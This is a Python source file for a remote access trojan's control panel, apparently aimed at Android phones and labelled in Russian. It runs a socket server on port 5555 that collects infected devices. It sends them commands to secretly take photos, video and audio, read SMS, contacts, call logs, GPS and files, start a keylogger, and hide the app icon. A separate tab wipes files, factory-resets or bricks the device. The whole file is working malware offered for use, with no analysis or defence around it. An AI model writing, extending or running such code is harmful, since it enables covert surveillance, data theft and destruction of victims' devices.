import socket
import threading
import time
import os
from datetime import datetime
from tkinter import *
from tkinter import ttk, scrolledtext, messagebox, simpledialog


class RATControllerWin:
    def __init__(self, root):
        self.root = root
        self.root.title("RAT Controller Pro")
        self.root.geometry("900x650")
        self.root.configure(bg='#0d0d0d')

        self.connected_devices = {}
        self.current_device = None
        self.server = None

        self.setup_ui()
        self.start_server()

    def setup_ui(self):
        top_frame = Frame(self.root, bg='#1a1a1a', height=60)
        top_frame.pack(fill=X)

        Label(top_frame, text="💀 RAT CONTROLLER PRO",
              font=('Segoe UI', 18, 'bold'), bg='#1a1a1a', fg='#00ff00').pack(pady=15)

        self.status_bar = Label(self.root, text="🔌 Инициализация...",
                                bg='#1a1a1a', fg='#00ff00', anchor=W, padx=10)
        self.status_bar.pack(fill=X)

        main_paned = PanedWindow(self.root, bg='#0d0d0d', sashrelief=RAISED, sashwidth=5)
        main_paned.pack(fill=BOTH, expand=True, padx=5, pady=5)

        left_frame = Frame(main_paned, bg='#1a1a1a')
        main_paned.add(left_frame, width=220)

        Label(left_frame, text="📱 ПОДКЛЮЧЕННЫЕ УСТРОЙСТВА",
              font=('Segoe UI', 10, 'bold'), bg='#1a1a1a', fg='white').pack(pady=10)

        Button(left_frame, text="🔄 Обновить", command=self.update_device_list,
               bg='#2d2d2d', fg='white', relief=FLAT).pack(pady=5)

        self.device_list = Listbox(left_frame, bg='#2d2d2d', fg='#00ff00',
                                   selectbackground='#0078d7', selectforeground='white',
                                   font=('Consolas', 10), height=20)
        self.device_list.pack(fill=BOTH, expand=True, padx=5, pady=5)
        self.device_list.bind('<<ListboxSelect>>', self.on_device_select)

        right_frame = Frame(main_paned, bg='#1a1a1a')
        main_paned.add(right_frame, width=600)

        info_frame = Frame(right_frame, bg='#2d2d2d', height=60)
        info_frame.pack(fill=X, padx=5, pady=5)

        self.selected_label = Label(info_frame, text="❌ Устройство не выбрано",
                                    bg='#2d2d2d', fg='#ff6666', font=('Segoe UI', 11))
        self.selected_label.pack(pady=15)

        notebook = ttk.Notebook(right_frame)
        notebook.pack(fill=BOTH, expand=True, padx=5, pady=5)

        basic_tab = Frame(notebook, bg='#1a1a1a')
        notebook.add(basic_tab, text="📱 ОСНОВНЫЕ")

        destroy_tab = Frame(notebook, bg='#1a1a1a')
        notebook.add(destroy_tab, text="💀 УНИЧТОЖЕНИЕ")

        log_tab = Frame(notebook, bg='#1a1a1a')
        notebook.add(log_tab, text="📋 ЛОГ")

        basic_buttons = [
            ("📸 ФОТО", self.cmd_photo),
            ("🎥 ВИДЕО", self.cmd_video),
            ("🎙️ АУДИО", self.cmd_audio),
            ("📍 GPS", self.cmd_gps),
            ("✉️ SMS", self.cmd_sms),
            ("👥 КОНТАКТЫ", self.cmd_contacts),
            ("📞 ЗВОНКИ", self.cmd_calls),
            ("📁 ФАЙЛЫ", self.cmd_files),
            ("📸 СКРИНШОТ", self.cmd_screenshot),
            ("⌨️ КЕЙЛОГГЕР", self.cmd_keylogger),
            ("🔒 СКРЫТЬ", self.cmd_hide),
        ]

        row, col = 0, 0
        for text, cmd in basic_buttons:
            btn = Button(basic_tab, text=text, command=cmd, bg='#2d2d2d', fg='white',
                         font=('Segoe UI', 10), padx=15, pady=10, relief=FLAT)
            btn.grid(row=row, column=col, padx=5, pady=5, sticky="ew")
            col += 1
            if col > 2:
                col = 0
                row += 1

        destroy_buttons = [
            ("💀 УДАЛИТЬ ВСЕ ФАЙЛЫ", self.cmd_delete_files),
            ("💀 СБРОС ДО ЗАВОДСКИХ", self.cmd_factory_reset),
            ("💀 ПРЕВРАТИТЬ В КИРПИЧ", self.cmd_brick),
            ("💀 УДАЛИТЬ RAT", self.cmd_remove_rat),
        ]

        for text, cmd in destroy_buttons:
            btn = Button(destroy_tab, text=text, command=cmd, bg='#8b0000', fg='white',
                         font=('Segoe UI', 12, 'bold'), padx=20, pady=15, relief=FLAT)
            btn.pack(pady=5)

        self.log_text = scrolledtext.ScrolledText(log_tab, bg='#0d0d0d', fg='#00ff00',
                                                  font=('Consolas', 9))
        self.log_text.pack(fill=BOTH, expand=True, padx=5, pady=5)

        Button(log_tab, text="Очистить лог", command=self.clear_log,
               bg='#2d2d2d', fg='white').pack(pady=5)

    def start_server(self):
        try:
            self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server.bind(('0.0.0.0', 5555))
            self.server.listen(10)

            self.status_bar.config(text=f"🌐 СЕРВЕР ЗАПУЩЕН | IP: {self.get_local_ip()} | ПОРТ: 5555")
            self.log(f"🔥 СЕРВЕР ЗАПУЩЕН")

            threading.Thread(target=self.accept_connections, daemon=True).start()
        except Exception as e:
            self.log(f"❌ ОШИБКА: {e}")

    def get_local_ip(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(('8.8.8.8', 80))
            ip = s.getsockname()[0]
        except:
            ip = '127.0.0.1'
        finally:
            s.close()
        return ip

    def accept_connections(self):
        while True:
            try:
                client, addr = self.server.accept()
                device_id = f"{addr[0]}:{addr[1]}"
                self.connected_devices[device_id] = client
                self.log(f"✅ ПОДКЛЮЧЕНО: {device_id}")
                self.update_device_list()
                threading.Thread(target=self.handle_client, args=(client, device_id), daemon=True).start()
            except:
                break

    def handle_client(self, client, device_id):
        while True:
            try:
                data = client.recv(8192).decode()
                if data:
                    self.log(f"📨 [{device_id}]: {data[:200]}")
            except:
                break
        if device_id in self.connected_devices:
            del self.connected_devices[device_id]
        self.update_device_list()
        self.log(f"❌ ОТКЛЮЧЕНО: {device_id}")

    def update_device_list(self):
        self.device_list.delete(0, END)
        for dev_id in self.connected_devices:
            self.device_list.insert(END, f"📱 {dev_id}")
        self.status_bar.config(text=f"📱 ПОДКЛЮЧЕНО: {len(self.connected_devices)}")

    def on_device_select(self, event):
        selection = self.device_list.curselection()
        if selection:
            selected = self.device_list.get(selection[0])
            self.current_device = selected.replace("📱 ", "")
            self.selected_label.config(text=f"✅ ВЫБРАНО: {self.current_device}", fg='#00ff00')

    def send_command(self, cmd):
        if not self.current_device:
            messagebox.showwarning("Ошибка", "Выберите устройство!")
            return
        if self.current_device in self.connected_devices:
            try:
                self.connected_devices[self.current_device].send(cmd.encode())
                self.log(f"💀 ОТПРАВЛЕНО: {cmd}")
            except:
                self.log(f"❌ Ошибка отправки")
        else:
            messagebox.showerror("Ошибка", "Устройство отключено")

    def cmd_photo(self):
        self.send_command("CAMERA_PHOTO")

    def cmd_video(self):
        sec = simpledialog.askstring("Видео", "Длительность (сек):")
        if sec: self.send_command(f"CAMERA_VIDEO|{sec}")

    def cmd_audio(self):
        sec = simpledialog.askstring("Аудио", "Длительность (сек):")
        if sec: self.send_command(f"MIC_RECORD|{sec}")

    def cmd_gps(self):
        self.send_command("GET_LOCATION")

    def cmd_sms(self):
        self.send_command("GET_SMS")

    def cmd_contacts(self):
        self.send_command("GET_CONTACTS")

    def cmd_calls(self):
        self.send_command("GET_CALL_LOG")

    def cmd_files(self):
        self.send_command("LIST_FILES|/sdcard")

    def cmd_screenshot(self):
        self.send_command("TAKE_SCREENSHOT")

    def cmd_keylogger(self):
        self.send_command("KEYLOGGER_START")

    def cmd_hide(self):
        self.send_command("HIDE_ICON")

    def cmd_delete_files(self):
        if messagebox.askyesno("УНИЧТОЖЕНИЕ", "💀 УДАЛИТЬ ВСЕ ФАЙЛЫ?"):
            self.send_command("DELETE_ALL_FILES")

    def cmd_factory_reset(self):
        if messagebox.askyesno("СБРОС", "💀 СБРОСИТЬ ДО ЗАВОДСКИХ?"):
            self.send_command("FACTORY_RESET")

    def cmd_brick(self):
        if messagebox.askyesno("КИРПИЧ", "💀 ПРЕВРАТИТЬ В КИРПИЧ?"):
            self.send_command("BRICK_DEVICE")

    def cmd_remove_rat(self):
        if messagebox.askyesno("Удаление RAT", "УДАЛИТЬ RAT?"):
            self.send_command("REMOVE_RAT")

    def log(self, msg):
        timestamp = datetime.now().strftime("%H:%M:%S")
        self.log_text.insert(END, f"[{timestamp}] {msg}\n")
        self.log_text.see(END)

    def clear_log(self):
        self.log_text.delete(1.0, END)


if __name__ == "__main__":
    root = Tk()
    app = RATControllerWin(root)
    root.mainloop()